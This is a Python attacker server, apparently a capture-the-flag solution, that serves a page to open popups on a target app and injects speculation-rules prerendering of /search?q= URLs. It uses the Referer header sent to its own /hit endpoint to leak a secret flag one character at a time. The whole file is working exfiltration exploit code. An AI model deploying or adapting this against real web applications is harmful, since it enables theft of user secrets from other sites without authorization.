#!/usr/bin/env python3
"""Attacker server: logs hits (with Referer), serves the orchestrator page and speculation rules.
Usage: atk.py <port> <target_origin_for_bot> <self_public_origin>
State: known prefix kept in prefix.txt (next to this script); updated on each leak.
"""
import json, os, sys, threading, time, urllib.parse
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler

PORT = int(sys.argv[1])
TARGET = sys.argv[2].rstrip('/')          # e.g. http://localhost:3000  (what the bot uses)
SELF = sys.argv[3].rstrip('/')            # public URL of this server (tunnel)
HERE = os.path.dirname(os.path.abspath(__file__))
PFILE = os.path.join(HERE, 'prefix.txt')
LOG = os.path.join(HERE, 'hits.log')
CHARSET = '{_}abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ-!?@#$%^&*().,:;+=~'
lock = threading.Lock()


def get_prefix():
    try:
        return open(PFILE).read().strip() or 'nite{'
    except FileNotFoundError:
        return 'nite{'


def set_prefix(p):
    with lock:
        cur = get_prefix()
        if len(p) > len(cur) and p.startswith(cur):
            open(PFILE, 'w').write(p)
            return True
    return False


PAGE = r"""<!doctype html><html><body><pre id=o></pre><script>
const TARGET = %(target)s, SELF = %(self)s, CS = %(cs)s, GROUP = %(group)d;
const log = s => { document.getElementById('o').textContent += s + '\n'; fetch(SELF + '/log?m=' + encodeURIComponent(s)).catch(()=>{}); };
let wins = [];
async function prefix() { return (await (await fetch(SELF + '/prefix?' + Math.random())).text()).trim(); }
function srFor(p, chars) {
  return '"' + SELF + '/rules?p=' + encodeURIComponent(p) + '&c=' + encodeURIComponent(chars) + '"';
}
const W = %(w)d, DWELL = %(dwell)d;
const sleep = ms => new Promise(r => setTimeout(r, ms));
async function round() {
  const p = await prefix();
  if (p.endsWith('}')) { log('done ' + p); return false; }
  log('round ' + p);
  const groups = [];
  for (let i = 0; i < CS.length; i += GROUP) groups.push(CS.slice(i, i + GROUP));
  let gi = 0, found = false;
  const watcher = (async () => {                 // polls prefix until the server learns a new char
    for (let t = 0; t < 200 && !found; t++) {
      await sleep(300);
      const q = await prefix().catch(() => p);
      if (q !== p) { found = true; log('learned ' + q); }
    }
  })();
  async function worker(wi) {                    // popup = not DevTools-controlled -> prerender allowed
    while (!found && gi < groups.length) {
      const g = groups[gi++];
      const u = TARGET + '/kn404?sr=' + encodeURIComponent(srFor(p, g));
      wins[wi] = window.open(u, 'w' + wi, 'width=420,height=320,left=' + (wi * 440));
      for (let t = 0; t < DWELL / 100 && !found; t++) await sleep(100);
    }
  }
  await Promise.all([...Array(W)].map((_, i) => worker(i)));
  for (let t = 0; t < 40 && !found; t++) await sleep(100);   // late hits
  if (!found) { log('no hit for ' + p + ', retrying'); }
  found = true; await watcher;
  return true;
}
(async () => { for (let k = 0; k < 400; k++) { if (!(await round())) break; } })();
</script></body></html>"""


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype='text/plain'):
        b = body.encode() if isinstance(body, str) else body
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(b)))
        self.send_header('Access-Control-Allow-Origin', '*')       # cross-origin rule sets need CORS
        self.send_header('Cache-Control', 'no-store')
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(u.query)
        ref = self.headers.get('Referer', '')
        line = f"{time.strftime('%H:%M:%S')} {self.path} ref={ref} purpose={self.headers.get('Sec-Purpose','')}"
        open(LOG, 'a').write(line + '\n')
        print(line, flush=True)
        if u.path == '/hit':                                        # the leak: Referer = matching search URL
            rq = urllib.parse.parse_qs(urllib.parse.urlparse(ref).query).get('q', [''])[0] if ref else ''
            if rq and set_prefix(rq):
                print('*** PREFIX ->', rq, flush=True)
            return self._send(200, b'GIF89a', 'image/gif')
        if u.path == '/prefix':
            return self._send(200, get_prefix())
        if u.path == '/rules':                                      # one prerender per candidate char
            p, chars = qs.get('p', [''])[0], qs.get('c', [''])[0]
            origin = self.headers.get('Origin') or TARGET           # absolute URLs on the app's origin
            urls = [origin + '/search?q=' + urllib.parse.quote(p + ch, safe='') for ch in chars]
            body = json.dumps({'prerender': [{'urls': urls, 'eagerness': 'immediate'}]})
            return self._send(200, body, 'application/speculationrules+json')
        if u.path in ('/', '/x'):                                   # orchestrator page for the bot
            page = PAGE % {'target': json.dumps(qs.get('t', [TARGET])[0]), 'self': json.dumps(SELF),
                           'cs': json.dumps(CHARSET), 'group': int(qs.get('g', ['10'])[0]),
                           'w': int(qs.get('w', ['2'])[0]), 'dwell': int(qs.get('d', ['2500'])[0])}
            return self._send(200, page, 'text/html')
        return self._send(404, 'nf')


ThreadingHTTPServer(('0.0.0.0', PORT), H).serve_forever()
